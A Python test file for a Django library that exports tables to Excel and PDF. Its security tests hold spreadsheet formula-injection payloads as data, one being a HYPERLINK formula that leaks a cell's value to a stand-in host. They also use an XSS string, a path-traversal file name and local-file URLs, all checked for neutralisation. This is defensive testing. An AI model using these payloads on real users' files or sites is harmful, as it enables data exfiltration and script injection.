"""djangom.exportar: la misma tabla a Excel y a PDF, con nombre de archivo y respuesta HTTP correctos.

Portadas de cimejal (crm/tests/test_reportes.py: encabezado con filtro y fechas, H18/H57 sin fórmulas, H53 aviso de
tabla vacía fuera de los datos, sufijo del periodo en el nombre, PDF con gráficas SVG, ficha PDF), Creativo (N39:
nombre de archivo y de hoja con «/», «:», comillas o más de 31 caracteres) y gardenia (crm/tests/test_crm.py
ExportarTests y la vista `exportar`: dinero con «$», hora local sin zona, columna congelada). Nuevas: tipos de celda,
totales, anchos, hoja de metadatos, filas como secuencias u objetos, acentos en Content-Disposition, dependencias.
"""

import re
import zipfile
from datetime import date, datetime
from decimal import Decimal
from io import BytesIO
from types import SimpleNamespace
from unittest import mock, skipUnless
from urllib.parse import unquote
from zoneinfo import ZoneInfo

from django.test import SimpleTestCase, override_settings
from django.utils.safestring import mark_safe
from openpyxl import load_workbook

from djangom.exportar import (
    Columna,
    DependenciaFaltante,
    Figura,
    Metadatos,
    Tabla,
    _dependencias,
    disposicion,
    excel,
    generar_excel,
    generar_pdf,
    html_pdf,
    nombre_archivo,
    nombre_hoja,
    pdf,
    respuesta_excel,
    respuesta_pdf,
)
from djangom.exportar.tabla import texto
from djangom.graficas import columnas as grafica_columnas
from djangom.periodo import periodo_mes, periodo_rango, periodo_trimestre

try:
    _dependencias.weasyprint()
    HAY_WEASYPRINT = True
except DependenciaFaltante:
    HAY_WEASYPRINT = False

MEXICO = ZoneInfo("America/Mexico_City")
MALICIOSOS = ['=HYPERLINK("https://malo.example/?x="&A1,"Ver")', "+1+1", "-2+3", "@SUMA(1)", "\t=1+1"]
COLUMNAS = [
    Columna("nombre", "Nombre"),
    Columna("pedidos", "Pedidos", "entero"),
    Columna("total", "Total", "dinero"),
    Columna("avance", "Avance", "porcentaje"),
    Columna("alta", "Alta", "fecha"),
    Columna("ultimo", "Último contacto", "fecha_hora"),
]


def tabla(filas=None, **opciones) -> Tabla:
    if filas is None:
        filas = [
            {
                "nombre": "Ana López",
                "pedidos": 3,
                "total": Decimal("1234.50"),
                "avance": 0.25,
                "alta": date(2026, 9, 1),
                "ultimo": datetime(2026, 9, 2, 20, 30, tzinfo=ZoneInfo("UTC")),
            },
            {"nombre": "Beto Ruiz", "pedidos": 1, "total": Decimal("-50"), "avance": 1, "alta": None, "ultimo": None},
        ]
    return Tabla(opciones.pop("titulo", "Clientes"), opciones.pop("columnas", COLUMNAS), filas, **opciones)


def libro(contenido: bytes):
    return load_workbook(BytesIO(contenido))


def hojas_xml(contenido: bytes) -> dict[str, bytes]:
    with zipfile.ZipFile(BytesIO(contenido)) as z:
        return {n: z.read(n) for n in z.namelist() if n.startswith("xl/worksheets/")}


def datos(ws, desde: int = 6) -> list[list]:
    return [[c.value for c in fila] for fila in ws.iter_rows(min_row=desde)]


class TablaTests(SimpleTestCase):
    def test_tipos_y_alineaciones_se_validan(self):
        with self.assertRaisesMessage(ValueError, "Tipo de columna desconocido"):
            Columna("x", "X", "moneda")
        with self.assertRaisesMessage(ValueError, "Alineación desconocida"):
            Columna("x", "X", alineacion="right")
        with self.assertRaises(ValueError):
            Columna("x", "X", ancho=0)
        with self.assertRaisesMessage(ValueError, "Columna repetida"):
            Tabla("T", [Columna("x", "X"), Columna("x", "Otra")])
        with self.assertRaisesMessage(ValueError, "no tiene columnas"):
            Tabla("T", [])

    def test_filas_como_diccionario_secuencia_u_objeto(self):
        cols = [Columna("a", "A"), Columna("b", "B", "entero")]
        t = Tabla("T", cols, [{"a": "uno", "b": 1}, ("dos", 2), SimpleNamespace(a="tres", b=3), ("corta",)])
        self.assertEqual(
            [[t.valor(f, c) for c in cols] for f in t.filas], [["uno", 1], ["dos", 2], ["tres", 3], ["corta", None]]
        )

    def test_filas_de_un_generador_se_leen_una_vez(self):
        t = Tabla("T", [Columna("a", "A")], ({"a": i} for i in range(3)))
        self.assertEqual(len(t.filas), 3)
        self.assertEqual(len(t.filas), 3)

    def test_texto_legible_por_tipo(self):
        casos = [
            (Columna("x", "X", "entero"), 1234567, "1,234,567"),
            (Columna("x", "X", "decimal"), 3.14159, "3.14"),
            (Columna("x", "X", "dinero"), Decimal("1234.5"), "$1,234.50"),
            (Columna("x", "X", "dinero"), -50, "-$50.00"),
            (Columna("x", "X", "porcentaje"), 0.256, "26%"),
            (Columna("x", "X", "porcentaje", decimales=1), 0.256, "25.6%"),
            (Columna("x", "X", "fecha"), date(2026, 9, 17), "17 sep 2026"),
            (
                Columna("x", "X", "fecha_hora"),
                datetime(2026, 9, 17, 20, 5, tzinfo=ZoneInfo("UTC")),
                "17 sep 2026 14:05",
            ),
            (Columna("x", "X"), True, "Sí"),
            (Columna("x", "X"), None, ""),
        ]
        for columna, valor, esperado in casos:
            with self.subTest(tipo=columna.tipo, valor=valor):
                self.assertEqual(texto(valor, columna), esperado)

    @override_settings(DJANGOM={"EXPORTAR_MONEDA": "€"})
    def test_la_moneda_se_configura(self):
        self.assertEqual(texto(10, Columna("x", "X", "dinero")), "€10.00")
        self.assertEqual(excel.formato(Columna("x", "X", "dinero"), 10), '"€"#,##0.00')

    def test_el_subtitulo_sale_del_periodo(self):
        self.assertEqual(tabla(periodo=periodo_mes(2026, 9)).texto_periodo, "Septiembre 2026")
        self.assertEqual(tabla(periodo=periodo_mes(2026, 9), subtitulo="Propio").texto_periodo, "Propio")


class ExcelTests(SimpleTestCase):
    def test_encabezado_filtro_congelado_y_filas(self):
        """cimejal test_excel_lleva_encabezado_teal_filtro_y_filas, con colores neutros."""
        ws = libro(generar_excel(tabla(periodo=periodo_mes(2026, 9))))["Clientes"]
        self.assertEqual(ws["A1"].value, "Clientes")
        self.assertEqual(ws["A2"].value, "Septiembre 2026")
        self.assertEqual([c.value for c in ws[5]], [c.titulo for c in COLUMNAS])
        self.assertEqual(ws.cell(row=5, column=1).fill.start_color.rgb[-6:], "374151")
        self.assertTrue(ws.cell(row=5, column=1).font.bold)
        self.assertEqual(ws.auto_filter.ref, "A5:F7")
        # Con más de 3 columnas se congela también la primera (cimejal y gardenia «B2»).
        self.assertEqual(ws.freeze_panes, "B6")
        self.assertEqual(ws.print_title_rows, "$5:$5")
        self.assertEqual([r[0] for r in datos(ws)], ["Ana López", "Beto Ruiz"])

    def test_con_pocas_columnas_solo_se_congela_el_encabezado(self):
        ws = libro(generar_excel(tabla(columnas=COLUMNAS[:2])))["Clientes"]
        self.assertEqual(ws.freeze_panes, "A6")

    def test_tipos_reales_de_celda(self):
        ws = libro(generar_excel(tabla()))["Clientes"]
        nombre, pedidos, total, avance, alta, ultimo = ws[6]
        self.assertEqual(nombre.data_type, "s")
        self.assertEqual((pedidos.value, pedidos.data_type, pedidos.number_format), (3, "n", "#,##0"))
        self.assertEqual((total.value, total.data_type, total.number_format), (1234.5, "n", '"$"#,##0.00'))
        self.assertEqual((avance.value, avance.number_format), (0.25, "0%"))
        self.assertEqual((alta.data_type, alta.number_format), ("d", "dd/mm/yyyy"))
        self.assertEqual(alta.value.date(), date(2026, 9, 1))
        # Hora local sin zona (gardenia: astimezone(local).replace(tzinfo=None)): 20:30 UTC son las 14:30.
        self.assertEqual((ultimo.data_type, ultimo.number_format), ("d", "dd/mm/yyyy hh:mm"))
        self.assertEqual(ultimo.value, datetime(2026, 9, 2, 14, 30))
        # Vacíos como celda vacía, no como texto «None».
        self.assertEqual([c.value for c in ws[7]][4:], [None, None])

    def test_fecha_con_hora_en_columna_de_fecha_queda_como_fecha_local(self):
        cols = [Columna("f", "F", "fecha")]
        tarde = datetime(2026, 9, 2, 3, 0, tzinfo=ZoneInfo("UTC"))  # 1 sep a las 21:00 en México
        ws = libro(generar_excel(Tabla("T", cols, [{"f": tarde}])))["T"]
        self.assertEqual(ws["A6"].value.date(), date(2026, 9, 1))
        self.assertEqual(ws["A6"].number_format, "dd/mm/yyyy")

    def test_decimales_explicitos(self):
        cols = [Columna("a", "A", "decimal", decimales=3), Columna("b", "B", "porcentaje", decimales=1)]
        ws = libro(generar_excel(Tabla("T", cols, [{"a": 1.5, "b": 0.5}])))["T"]
        self.assertEqual([ws["A6"].number_format, ws["B6"].number_format], ["#,##0.000", "0.0%"])

    def test_si_no_y_booleanos(self):
        ws = libro(generar_excel(Tabla("T", [Columna("a", "A")], [{"a": True}, {"a": False}])))["T"]
        self.assertEqual([ws["A6"].value, ws["A7"].value], ["Sí", "No"])

    def test_totales_en_negritas_fuera_del_filtro(self):
        t = tabla(totales={"nombre": "Total", "pedidos": 4, "total": Decimal("1184.50")})
        ws = libro(generar_excel(t))["Clientes"]
        fila = ws[8]
        self.assertEqual([c.value for c in fila][:3], ["Total", 4, 1184.5])
        self.assertTrue(all(c.font.bold for c in fila))
        self.assertEqual(fila[2].number_format, '"$"#,##0.00')
        self.assertEqual(fila[0].fill.start_color.rgb[-6:], "F3F4F6")
        self.assertEqual(ws.auto_filter.ref, "A5:F7")  # el filtro no ordena los totales con las filas

    def test_totales_como_secuencia(self):
        ws = libro(generar_excel(tabla(totales=["Total", 4])))["Clientes"]
        self.assertEqual([c.value for c in ws[8]], ["Total", 4, None, None, None, None])

    def test_anchos_fijos_y_automaticos(self):
        cols = [
            Columna("a", "A", ancho=28),
            Columna("b", "Una descripción"),
            Columna("c", "C"),
            Columna("d", "D"),
        ]
        filas = [{"a": "x", "b": "corta", "c": "y" * 200, "d": ""}]
        ws = libro(generar_excel(Tabla("T", cols, filas)))["T"]
        anchos = [ws.column_dimensions[letra].width for letra in "ABCD"]
        # Fijo (gardenia), el título manda, tope de 60 y mínimo de 8 (cimejal).
        self.assertEqual(anchos, [28, len("Una descripción") + 2, 60, 8])

    def test_ancho_automatico_mide_el_texto_legible(self):
        cols = [Columna("t", "T", "dinero")]
        ws = libro(generar_excel(Tabla("T", cols, [{"t": Decimal("1234567.5")}])))["T"]
        self.assertEqual(ws.column_dimensions["A"].width, len("$1,234,567.50") + 2)

    def test_alineacion_y_envolver(self):
        cols = [Columna("a", "A", alineacion="centro"), Columna("b", "B", envolver=True), Columna("c", "C", "entero")]
        ws = libro(generar_excel(Tabla("T", cols, [{"a": "x", "b": "largo", "c": 1}])))["T"]
        self.assertEqual(ws["A6"].alignment.horizontal, "center")
        self.assertTrue(ws["B6"].alignment.wrap_text)
        self.assertEqual(ws["C5"].alignment.horizontal, "right")  # el encabezado de un número, a la derecha

    def test_columnas_solo_del_pdf_no_van(self):
        cols = [Columna("a", "A"), Columna("b", "Solo PDF", excel=False)]
        ws = libro(generar_excel(Tabla("T", cols, [{"a": 1, "b": 2}])))["T"]
        self.assertEqual([c.value for c in ws[5]], ["A"])

    def test_tabla_vacia_deja_el_aviso_fuera_del_area_de_datos(self):
        """cimejal H53: el aviso va arriba de los encabezados y no hay filas de datos."""
        t = tabla([], vacio="Ningún cliente coincide con estos filtros.")
        ws = libro(generar_excel(t))["Clientes"]
        self.assertEqual(ws["A4"].value, "Ningún cliente coincide con estos filtros.")
        self.assertEqual([c.value for c in ws[5]], [c.titulo for c in COLUMNAS])
        self.assertEqual(ws.max_row, 5)  # antes de leer A6: leer una celda la crea
        self.assertIsNone(ws["A6"].value)
        self.assertEqual(ws.auto_filter.ref, "A5:F5")

    def test_la_nota_va_arriba_del_encabezado(self):
        ws = libro(generar_excel(tabla(nota="El rango corta meses.")))["Clientes"]
        self.assertEqual(ws["A4"].value, "El rango corta meses.")

    def test_sin_cabecera_el_encabezado_va_en_la_fila_1(self):
        """Gardenia: un Excel para reimportar, con los encabezados en la fila 1 y congelado en B2."""
        ws = libro(generar_excel(tabla(), cabecera=False))["Clientes"]
        self.assertEqual(ws["A1"].value, "Nombre")
        self.assertEqual(ws["A2"].value, "Ana López")
        self.assertEqual(ws.freeze_panes, "B2")
        self.assertEqual(ws.auto_filter.ref, "A1:F3")

    def test_hoja_de_metadatos(self):
        meta = Metadatos(
            por="Ana López",
            generado=datetime(2026, 10, 16, 18, 5, tzinfo=ZoneInfo("UTC")),
            filtros={"Vendedora": "Ana", "Etapa": "Cerrado"},
        )
        contenido = generar_excel(tabla(periodo=periodo_trimestre(2026, 3)), metadatos=meta)
        lb = libro(contenido)
        self.assertEqual(lb.sheetnames, ["Clientes", "Metadatos"])
        self.assertEqual(lb["Clientes"]["A3"].value, "Generado el 16 oct 2026 a las 12:05 por Ana López")
        filas = [[c.value for c in f] for f in lb["Metadatos"].iter_rows()]
        self.assertEqual(filas[0], ["Generado el", datetime(2026, 10, 16, 12, 5)])
        self.assertEqual(filas[1], ["Generado por", "Ana López"])
        self.assertEqual(filas[2], ["Periodo", "T3 2026 (jul–sep)"])
        self.assertEqual(filas[4:], [["Filtros", None], ["Vendedora", "Ana"], ["Etapa", "Cerrado"]])
        self.assertEqual(lb.properties.creator, "Ana López")

    def test_sin_metadatos_no_hay_hoja_ni_autor_openpyxl(self):
        lb = libro(generar_excel(tabla()))
        self.assertEqual(lb.sheetnames, ["Clientes"])
        self.assertNotEqual(lb.properties.creator, "openpyxl")
        self.assertEqual(lb.properties.title, "Clientes")

    def test_varias_tablas_una_hoja_cada_una_con_nombre_unico(self):
        tablas = [tabla(), tabla(titulo="clientes"), tabla(titulo="Ventas", hoja="Detalle: 2026/09")]
        self.assertEqual(libro(generar_excel(tablas)).sheetnames, ["Clientes", "clientes (2)", "Detalle- 2026-09"])

    def test_ninguna_tabla_es_un_error(self):
        with self.assertRaises(ValueError):
            generar_excel([])

    @override_settings(DJANGOM={"EXPORTAR_EXCEL_COLORES": {"encabezado": "0E2D66"}})
    def test_colores_configurables(self):
        ws = libro(generar_excel(tabla()))["Clientes"]
        self.assertEqual(ws["A5"].fill.start_color.rgb[-6:], "0E2D66")


class NombreDeHojaTests(SimpleTestCase):
    """Creativo N39: Excel no admite []:*?/\\ ni más de 31 caracteres; openpyxl daba ValueError y la descarga, 500."""

    def test_caracteres_prohibidos_y_largo(self):
        casos = {
            "RFT/001: [A]*?": "RFT-001- -A-",
            "x" * 40: "x" * 31,
            "'Citada'": "Citada",
            "   ": "Hoja",
            "": "Hoja",
        }
        for titulo, esperado in casos.items():
            with self.subTest(titulo=titulo):
                self.assertEqual(nombre_hoja(titulo, set()), esperado)

    def test_repetidos_sin_distinguir_mayusculas_y_dentro_del_largo(self):
        usados: set[str] = set()
        nombres = [nombre_hoja("y" * 40, usados) for _ in range(3)] + [nombre_hoja("Y" * 31, usados)]
        self.assertEqual(nombres[0], "y" * 31)
        self.assertEqual(nombres[1], "y" * 27 + " (2)")
        self.assertEqual(nombres[2], "y" * 27 + " (3)")
        self.assertEqual(nombres[3], "Y" * 27 + " (4)")
        self.assertTrue(all(len(n) <= 31 for n in nombres))

    def test_history_esta_reservado(self):
        self.assertEqual(nombre_hoja("History", set()), "History (2)")

    def test_el_libro_se_abre_con_cualquier_titulo(self):
        t = tabla(titulo="Relación RFT/2026: «cliente» [*?]")
        self.assertEqual(libro(generar_excel(t)).sheetnames, ["Relación RFT-2026- «cliente» -"])


class InyeccionDeFormulasTests(SimpleTestCase):
    """cimejal H18 y H57: un texto que empieza con =, +, -, @ no se vuelve fórmula en ninguna celda del libro."""

    def contenido(self):
        cols = [Columna("nombre", m) for m in ("Nombre",)] + [Columna("nota", "=Nota"), Columna("n", "N", "entero")]
        filas = [{"nombre": m, "nota": f"-{i}", "n": i} for i, m in enumerate(MALICIOSOS)]
        t = Tabla("=Titulo", cols, filas, subtitulo="+subtítulo", totales={"nombre": "=SUMA(C6:C10)", "n": 10})
        meta = Metadatos(por="@usuario", filtros={"=filtro": "-valor"})
        return generar_excel(t, metadatos=meta)

    def test_ninguna_hoja_tiene_formulas(self):
        for nombre, xml in hojas_xml(self.contenido()).items():
            with self.subTest(hoja=nombre):
                self.assertNotIn(b"<f>", xml)
                self.assertNotIn(b"<f ", xml)

    def test_los_textos_quedan_intactos_y_con_prefijo_de_comilla(self):
        lb = libro(self.contenido())
        celdas = [c for ws in lb.worksheets for f in ws.iter_rows() for c in f if isinstance(c.value, str)]
        peligrosas = [c for c in celdas if c.value.startswith(excel.INICIO_FORMULA)]
        valores = {c.value for c in peligrosas}
        self.assertTrue(set(MALICIOSOS) <= valores)
        self.assertTrue({"=Titulo", "+subtítulo", "=Nota", "=SUMA(C6:C10)", "@usuario", "=filtro", "-valor"} <= valores)
        for celda in peligrosas:
            with self.subTest(valor=celda.value):
                self.assertEqual(celda.data_type, "s")
                self.assertTrue(celda.quotePrefix)

    def test_los_numeros_negativos_siguen_siendo_numeros(self):
        ws = libro(generar_excel(Tabla("T", [Columna("n", "N", "entero")], [{"n": -5}])))["T"]
        self.assertEqual((ws["A6"].value, ws["A6"].data_type, ws["A6"].quotePrefix), (-5, "n", False))


class NombreDeArchivoTests(SimpleTestCase):
    def test_con_el_sufijo_del_periodo(self):
        """cimejal test_nombre_de_archivo_con_el_sufijo_del_periodo («cimejal-bajas-2026-T3.xlsx»)."""
        self.assertEqual(nombre_archivo("bajas", "xlsx", periodo_trimestre(2026, 3)), "bajas-2026-T3.xlsx")
        self.assertEqual(nombre_archivo("ventas", ".pdf", periodo_mes(2026, 9)), "ventas-2026-09.pdf")
        rango = periodo_rango(date(2026, 9, 1), date(2026, 9, 15))
        self.assertEqual(nombre_archivo("ventas", "pdf", rango), "ventas-2026-09-01_2026-09-15.pdf")
        self.assertEqual(nombre_archivo("contactos", "xlsx", fecha=date(2026, 10, 16)), "contactos-2026-10-16.xlsx")

    def test_sin_caracteres_prohibidos(self):
        """Creativo N39: un folio con «/», «:» o comillas armaba un nombre inválido."""
        self.assertEqual(nombre_archivo('relacion RFT/001: "x"', "pdf"), "relacion RFT-001- -x.pdf")
        self.assertEqual(nombre_archivo("../../etc/passwd", "pdf"), "etc-passwd.pdf")
        self.assertEqual(nombre_archivo("a\r\nb", "pdf"), "a-b.pdf")
        self.assertEqual(nombre_archivo("///", "pdf"), "archivo.pdf")

    def test_ascii_va_entre_comillas(self):
        self.assertEqual(disposicion("ventas-2026-T3.xlsx"), 'attachment; filename="ventas-2026-T3.xlsx"')
        self.assertEqual(disposicion("ventas.pdf", adjunto=False), 'inline; filename="ventas.pdf"')

    def test_acentos_con_filename_estrella(self):
        """RFC 5987/6266: `filename` en ASCII para los navegadores viejos y `filename*` en UTF-8."""
        valor = disposicion("Año fiscal · Señales-2026.xlsx")
        self.assertTrue(valor.startswith('attachment; filename="Ano fiscal Senales-2026.xlsx"; '))
        cifrado = re.search(r"filename\*=UTF-8''(\S+)$", valor)[1]
        self.assertNotIn(" ", cifrado)
        self.assertEqual(unquote(cifrado), "Año fiscal · Señales-2026.xlsx")
        valor.encode("latin-1")  # un encabezado HTTP no lleva nada fuera de latin-1

    def test_nombre_descompuesto_se_normaliza(self):
        self.assertEqual(nombre_archivo("An\u0303o", "pdf"), "A\u00f1o.pdf")


class RespuestaExcelTests(SimpleTestCase):
    def test_descarga_con_acentos_y_periodo_de_la_tabla(self):
        r = respuesta_excel(tabla(periodo=periodo_trimestre(2026, 3)), "Señales")
        self.assertEqual(r.status_code, 200)
        self.assertEqual(r["Content-Type"], excel.CONTENT_TYPE)
        self.assertIn('filename="Senales-2026-T3.xlsx"', r["Content-Disposition"])
        self.assertIn("filename*=UTF-8''Se%C3%B1ales-2026-T3.xlsx", r["Content-Disposition"])
        self.assertEqual(libro(r.content).sheetnames, ["Clientes"])

    def test_el_periodo_explicito_manda_y_pasa_opciones(self):
        meta = Metadatos(por="Ana")
        r = respuesta_excel(tabla(periodo=periodo_mes(2026, 9)), "ventas", periodo=periodo_mes(2026, 8), metadatos=meta)
        self.assertEqual(r["Content-Disposition"], 'attachment; filename="ventas-2026-08.xlsx"')
        self.assertIn("Metadatos", libro(r.content).sheetnames)

    def test_sin_openpyxl_el_error_dice_que_extra_falta(self):
        with mock.patch.dict("sys.modules", {"openpyxl": None}):
            with self.assertRaisesMessage(DependenciaFaltante, "extra «excel»"):
                generar_excel(tabla())


class HtmlPdfTests(SimpleTestCase):
    """El HTML del PDF, sin WeasyPrint: lo que llega a la hoja."""

    def test_tabla_con_textos_legibles_y_totales(self):
        html = html_pdf(tabla(periodo=periodo_mes(2026, 9), totales={"nombre": "Total", "pedidos": 4}))
        self.assertIn("<h1>Clientes</h1>", html)
        self.assertIn('<p class="dm-pdf-sub">Septiembre 2026</p>', html)
        self.assertIn("$1,234.50", html)
        self.assertIn("-$50.00", html)
        self.assertIn("25%", html)
        self.assertIn("1 sep 2026", html)
        self.assertIn("2 sep 2026 14:30", html)
        self.assertIn('<thead><tr><th class="dm-izquierda">Nombre</th><th class="dm-derecha dm-nw">Pedidos</th>', html)
        self.assertRegex(html, r"<tfoot><tr><td[^>]*>Total</td><td[^>]*>4</td>")

    def test_encabezado_repetido_y_numeracion(self):
        html = html_pdf(tabla())
        self.assertIn("display: table-header-group", html)
        self.assertIn('content: "Página " counter(page) " de " counter(pages)', html)
        self.assertIn("string-set: dm-titulo content()", html)
        self.assertIn("content: string(dm-titulo)", html)
        self.assertIn("size: letter landscape;", html)

    def test_tokens_dm_sin_marca_y_css_extra(self):
        html = html_pdf(tabla(), css_extra=":root { --dm-encabezado-fondo: #0e2d66; }", orientacion="vertical")
        self.assertIn("--dm-encabezado-fondo: #374151", html)
        self.assertLess(html.index("#374151"), html.index("#0e2d66"))  # el del proyecto va después y gana
        self.assertIn("size: letter portrait;", html)
        css = pdf.CSS.read_text(encoding="utf-8")
        colores = set(re.findall(r"#[0-9a-fA-F]{3,6}\b", css))
        self.assertFalse({"#4a9ea6", "#2f7a81", "#075788"} & {c.lower() for c in colores})
        self.assertNotIn("Inter", css)

    def test_orientacion_desconocida(self):
        with self.assertRaises(ValueError):
            html_pdf(tabla(), orientacion="apaisada")

    def test_escapa_los_textos(self):
        maligno = '<script>alert("x")</script> & Cía'
        html = html_pdf(Tabla(maligno, [Columna("a", maligno)], [{"a": maligno}], nota=maligno))
        self.assertNotIn("<script>alert", html)
        self.assertIn("&lt;script&gt;", html)

    def test_el_pie_no_rompe_la_cadena_css(self):
        """El pie va dentro de content: "…" en <style>: sin comillas, diagonales, < ni >."""
        meta = Metadatos(por='Ana "la jefa" </style><script>', generado=datetime(2026, 10, 16, 18, 5, tzinfo=MEXICO))
        html = html_pdf(tabla(titulo="Ventas & Cía 'Norte'"), metadatos=meta)
        pie = re.search(r'@bottom-left \{ content: "([^"]*)"; \}', html)[1]
        self.assertEqual(pie, "Ventas & Cía Norte · Generado el 16 oct 2026 a las 18:05 por Ana la jefa /style script")
        self.assertEqual(html.count("</style>"), 1)

    def test_tabla_vacia_con_su_aviso(self):
        html = html_pdf(tabla([], vacio="Ningún cliente coincide."))
        self.assertIn('<p class="dm-pdf-vacio">Ningún cliente coincide.</p>', html)
        self.assertNotIn("<table", html)

    def test_columnas_solo_del_excel_no_van(self):
        cols = [Columna("a", "Visible"), Columna("b", "Interna", pdf=False)]
        html = html_pdf(Tabla("T", cols, [{"a": 1, "b": "oculto"}]))
        self.assertIn("Visible", html)
        self.assertNotIn("oculto", html)

    def test_metadatos_y_filtros(self):
        meta = Metadatos(
            por="Ana", generado=datetime(2026, 10, 16, 9, 0, tzinfo=MEXICO), filtros=[("Etapa", "Cerrado")]
        )
        html = html_pdf(tabla(), metadatos=meta)
        self.assertIn('<p class="dm-pdf-gen">Generado el 16 oct 2026 a las 09:00 por Ana</p>', html)
        self.assertIn("<dt>Etapa</dt><dd>Cerrado</dd>", html)

    def test_graficas_svg_incrustadas(self):
        """cimejal test_pdf_con_las_tarjetas_dibujadas_por_svg: la gráfica es el SVG de djangom.graficas."""
        svg = grafica_columnas([("Ene", 10), ("Feb", 25)], titulo="Ventas")
        html = html_pdf(tabla(), figuras=[Figura("Ventas por mes", svg, nota="Cifras en pesos")])
        self.assertIn("<figcaption>Ventas por mes</figcaption>", html)
        self.assertIn(str(svg), html)
        self.assertIn("Cifras en pesos", html)
        # Un str que no es SafeString se escapa: no se incrusta HTML sin querer.
        html = html_pdf(tabla(), figuras=[Figura("X", "<svg><script/></svg>")])
        self.assertIn("&lt;svg&gt;", html)

    def test_varias_tablas_con_su_titulo(self):
        html = html_pdf([tabla(), tabla(titulo="Proveedores")], titulo="Directorio")
        self.assertIn("<h1>Directorio</h1>", html)
        self.assertIn("<h2>Clientes</h2>", html)
        self.assertIn("<h2>Proveedores</h2>", html)

    def test_una_tabla_no_repite_su_titulo(self):
        self.assertNotIn("<h2>", html_pdf(tabla()))

    def test_sin_weasyprint_el_error_dice_que_extra_falta(self):
        with mock.patch.dict("sys.modules", {"weasyprint": None}):
            with self.assertRaisesMessage(DependenciaFaltante, "extra «pdf»"):
                generar_pdf(tabla())
            with self.assertRaises(DependenciaFaltante):
                respuesta_pdf(tabla(), "x")

    def test_sin_pango_el_error_lo_dice(self):
        """Creativo y cimejal: en macOS WeasyPrint se importa pero no halla pango (OSError)."""
        import builtins

        importar = builtins.__import__

        def sin_pango(nombre, *args, **kwargs):
            if nombre == "weasyprint":
                raise OSError("cannot load library 'libpango-1.0-0'")
            return importar(nombre, *args, **kwargs)

        with mock.patch("builtins.__import__", sin_pango):
            with self.assertRaisesMessage(DependenciaFaltante, "pango"):
                _dependencias.weasyprint()


@skipUnless(HAY_WEASYPRINT, "WeasyPrint no está instalado (extra «pdf»)")
class PdfRealTests(SimpleTestCase):
    def test_pdf_de_una_tabla_larga_con_grafica(self):
        """cimejal test_ficha_pdf y test_pdf_con_las_tarjetas: un PDF real, en varias hojas."""
        filas = [{"nombre": f"Cliente {i:03d}", "pedidos": i, "total": Decimal(i * 10)} for i in range(120)]
        svg = grafica_columnas([("Ene", 10), ("Feb", 25), ("Mar", 18)], titulo="Ventas")
        opciones = {"figuras": [Figura("Ventas", svg)]}
        t = tabla(filas, totales={"nombre": "Total"})
        self.assertTrue(generar_pdf(t, **opciones).startswith(b"%PDF"))
        documento = _dependencias.weasyprint().HTML(string=html_pdf(t, **opciones)).render()
        self.assertGreater(len(documento.pages), 1)

    def test_respuesta_pdf(self):
        r = respuesta_pdf(tabla(), "Señales", periodo=periodo_mes(2026, 9), adjunto=False)
        self.assertEqual(r["Content-Type"], "application/pdf")
        self.assertTrue(r["Content-Disposition"].startswith('inline; filename="Senales-2026-09.pdf"; filename*='))
        self.assertTrue(r.content.startswith(b"%PDF"))

    def test_sin_recursos_de_red_ni_archivos(self):
        """cimejal FetcherCRM: el PDF no pide nada fuera de `data:`."""
        modulo = _dependencias.weasyprint()
        fetcher = pdf._fetcher(modulo)
        llamar = fetcher.fetch if hasattr(fetcher, "fetch") else fetcher
        for url in ("file:///etc/hosts", "http://127.0.0.1:1/x.png"):
            with self.subTest(url=url), self.assertRaises(ValueError):
                llamar(url)
        html = mark_safe('<img src="file:///etc/hosts"><p>hola</p>')
        self.assertTrue(pdf.html_a_pdf(html).startswith(b"%PDF"))


class EstiloEnCacheTests(SimpleTestCase):
    """Banco de carga (2026-10-31): el estilo de cada celda de datos se arma una vez por columna, formato y comilla, y
    las demás copian su StyleArray (asignar borde, fuente y formato por celda era dos tercios del export). Cada celda
    debe quedar con el mismo estilo que antes, también en el libro de solo escritura y con varias hojas."""

    def _tablas(self, n: int):
        cols_a = [
            Columna("texto", "Texto", alineacion="centro"),
            Columna("monto", "Monto", "dinero"),
            Columna("dia", "Día", "fecha"),
        ]
        cols_b = [Columna("texto", "Otra", envolver=True), Columna("monto", "Cantidad", "entero")]
        filas = [
            {"texto": "=SUMA(A1)" if i % 3 == 0 else f"fila {i}", "monto": Decimal(i) if i % 4 else None,
             "dia": date(2026, 1, 1 + i % 28) if i % 2 else datetime(2026, 1, 1, 9, 30)}
            for i in range(n)
        ]  # fmt: skip
        return [
            Tabla("A", cols_a, filas, totales={"texto": "Total", "monto": Decimal("9")}),
            Tabla("B", cols_b, filas),
        ]

    def _revisar(self, n: int):
        tablas = self._tablas(n)
        wb = libro(generar_excel(tablas))
        for tabla in tablas:
            ws = wb[tabla.titulo]
            for r, fila in enumerate(tabla.filas, start=6):
                for c, columna in enumerate(tabla.columnas, start=1):
                    celda = ws.cell(row=r, column=c)
                    valor = fila[columna.clave]
                    if isinstance(valor, datetime) and columna.tipo == "fecha":
                        valor = valor.date()
                    self.assertEqual(celda.number_format, excel.formato(columna, valor) or "General")
                    self.assertEqual(celda.border.bottom.style, "hair")
                    self.assertEqual(bool(celda.quotePrefix), isinstance(valor, str) and valor.startswith("="))
                    self.assertEqual(celda.alignment.horizontal, {"centro": "center"}.get(columna.alineacion))
                    self.assertEqual(bool(celda.alignment.wrap_text), columna.envolver)
                    self.assertFalse(celda.font.b)
            if tabla.totales is not None:
                total = ws.cell(row=6 + len(tabla.filas), column=2)
                self.assertTrue(total.font.b)
                self.assertEqual(total.border.top.style, "thin")
                self.assertEqual(total.fill.start_color.rgb[-6:], "F3F4F6")

    def test_libro_normal(self):
        self._revisar(30)

    def test_libro_de_solo_escritura(self):
        self._revisar(2100)


class TurnoDeExportesTests(SimpleTestCase):
    """Banco de carga (2026-10-31): varios exportes a la vez en los 8 hilos de un worker lo llevaron a 690 MB y al OOM.
    `EXPORTAR_SIMULTANEOS` pone tope por proceso; los demás esperan."""

    def test_no_pasan_del_tope_y_es_reentrante(self):
        import threading
        import time

        from djangom.exportar.turno import turno

        dentro, maximo, candado = [0], [0], threading.Lock()

        def trabajo():
            with turno():
                with turno():  # anidado en el mismo hilo: no se espera a sí mismo
                    with candado:
                        dentro[0] += 1
                        maximo[0] = max(maximo[0], dentro[0])
                    time.sleep(0.02)
                    with candado:
                        dentro[0] -= 1

        with self.settings(DJANGOM={"EXPORTAR_SIMULTANEOS": 2}):
            hilos = [threading.Thread(target=trabajo) for _ in range(6)]
            for h in hilos:
                h.start()
            for h in hilos:
                h.join(5)
        self.assertEqual(maximo[0], 2)
